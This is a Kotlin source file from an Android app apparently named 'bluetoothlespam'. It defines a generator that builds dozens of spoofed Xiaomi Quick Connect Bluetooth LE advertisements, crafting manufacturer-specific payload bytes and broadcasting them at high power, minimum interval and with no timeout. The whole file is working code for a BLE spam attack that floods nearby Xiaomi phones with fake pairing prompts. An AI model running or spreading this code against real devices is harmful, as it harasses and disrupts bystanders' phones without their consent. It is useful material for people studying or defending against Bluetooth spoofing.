package de.simon.dankelmann.bluetoothlespam.AdvertisementSetGenerators

import android.bluetooth.le.AdvertisingSetParameters
import de.simon.dankelmann.bluetoothlespam.Callbacks.GenericAdvertisingCallback
import de.simon.dankelmann.bluetoothlespam.Callbacks.GenericAdvertisingSetCallback
import de.simon.dankelmann.bluetoothlespam.Enums.AdvertiseMode
import de.simon.dankelmann.bluetoothlespam.Enums.AdvertisementSetRange
import de.simon.dankelmann.bluetoothlespam.Enums.AdvertisementSetType
import de.simon.dankelmann.bluetoothlespam.Enums.AdvertisementTarget
import de.simon.dankelmann.bluetoothlespam.Enums.PrimaryPhy
import de.simon.dankelmann.bluetoothlespam.Enums.SecondaryPhy
import de.simon.dankelmann.bluetoothlespam.Enums.TxPowerLevel
import de.simon.dankelmann.bluetoothlespam.Helpers.StringHelpers
import de.simon.dankelmann.bluetoothlespam.Models.AdvertisementSet
import de.simon.dankelmann.bluetoothlespam.Models.ManufacturerSpecificData

class XiaomiQuickConnectAdvertisementSetGenerator : IAdvertisementSetGenerator {

    // Based on payload structure observed in ars2nb/blespam (MIT).
    private val _manufacturerId = 0x038F

    private fun payload(byte1: String, byte2: String, value: Int): String {
        val prefix = "160120"
        val middle = "170A00000000885011B1FF"
        val suffix = "000000000000"
        return (prefix + byte1 + byte2 + middle + String.format("%04X", value) + suffix).uppercase()
    }

    override fun getAdvertisementSets(inputData: Map<String, String>?): List<AdvertisementSet> {
        val data = inputData ?: buildMap {
            val byte1Options = listOf("A1")
            val byte2Options = listOf("42", "4E")
            for (b1 in byte1Options) {
                for (b2 in byte2Options) {
                    for (value in 0x0320..0x0350) {
                        val hex = payload(b1, b2, value)
                        put(hex, "Xiaomi Quick Connect $b1$b2 ${String.format("%04X", value)}")
                    }
                }
            }
        }

        return data.map { (hex, name) ->
            AdvertisementSet().apply {
                target = AdvertisementTarget.ADVERTISEMENT_TARGET_XIAOMI
                type = AdvertisementSetType.ADVERTISEMENT_TYPE_XIAOMI_QUICK_CONNECT
                range = AdvertisementSetRange.ADVERTISEMENTSET_RANGE_CLOSE

                advertiseSettings.advertiseMode = AdvertiseMode.ADVERTISEMODE_LOW_LATENCY
                advertiseSettings.txPowerLevel = TxPowerLevel.TX_POWER_HIGH
                advertiseSettings.connectable = false
                advertiseSettings.timeout = 0

                advertisingSetParameters.legacyMode = true
                advertisingSetParameters.interval = AdvertisingSetParameters.INTERVAL_MIN
                advertisingSetParameters.txPowerLevel = TxPowerLevel.TX_POWER_HIGH
                advertisingSetParameters.primaryPhy = PrimaryPhy.PHY_LE_1M
                advertisingSetParameters.secondaryPhy = SecondaryPhy.PHY_LE_1M
                advertisingSetParameters.scanable = false
                advertisingSetParameters.connectable = false

                advertiseData.includeDeviceName = false
                advertiseData.includeTxPower = false
                advertiseData.manufacturerData.add(
                    ManufacturerSpecificData().apply {
                        manufacturerId = _manufacturerId
                        manufacturerSpecificData = StringHelpers.decodeHex(hex)
                    }
                )

                title = name
                advertisingSetCallback = GenericAdvertisingSetCallback()
                advertisingCallback = GenericAdvertisingCallback()
            }
        }
    }
}
